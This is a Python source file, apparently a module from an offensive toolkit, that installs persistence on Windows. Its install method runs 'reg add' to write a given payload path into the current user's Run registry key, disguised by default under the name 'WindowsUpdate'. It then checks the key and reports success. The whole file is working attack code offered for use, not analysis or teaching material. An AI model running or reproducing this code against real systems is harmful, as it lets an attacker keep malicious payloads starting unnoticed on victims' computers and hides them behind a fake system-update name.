import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class PersistenceRegistry:
    def __init__(self, logger=None):
        self.name = "Registry Persistence"
        self.description = "Establish real persistence via Windows registry modifications"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def install(self, payload_path: str, key_name: str = "WindowsUpdate", registry_path: str = None) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "persistence_id": None
        }
        
        if not registry_path:
            registry_path = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        
        try:
            if self.logger:
                self.logger.log(f"Installing Registry Persistence", LogLevel.WARNING, indent=1)
                self.logger.log(f"Registry path: {registry_path}", LogLevel.INFO, indent=2)
                self.logger.log(f"Payload: {payload_path}", LogLevel.INFO, indent=2)
            
            persistence_result = self._install_registry_persistence(registry_path, key_name, payload_path)
            
            if persistence_result:
                results["status"] = "successful"
                results["details"]["persistence_installed"] = True
                results["details"]["location"] = registry_path
                results["details"]["key_name"] = key_name
                results["details"]["payload_path"] = payload_path
                results["details"]["method"] = "registry_run_key"
                results["persistence_id"] = f"reg_{key_name}_{hash(payload_path) % 10000}"
                
                if self.logger:
                    self.logger.log(f"Registry persistence installed", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Registry modification failed"
                if self.logger:
                    self.logger.log(f"Failed to install persistence", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _install_registry_persistence(self, registry_path: str, key_name: str, payload_path: str) -> bool:
        try:
            reg_cmd = [
                "reg",
                "add",
                registry_path,
                "/v", key_name,
                "/d", payload_path,
                "/f"
            ]
            
            result = subprocess.run(
                reg_cmd,
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0:
                try:
                    verify_cmd = ["reg", "query", registry_path, "/v", key_name]
                    verify_result = subprocess.run(verify_cmd, capture_output=True, timeout=5)
                    return verify_result.returncode == 0
                except:
                    return True
            
            return False
        except:
            return False

persist_module = PersistenceRegistry()
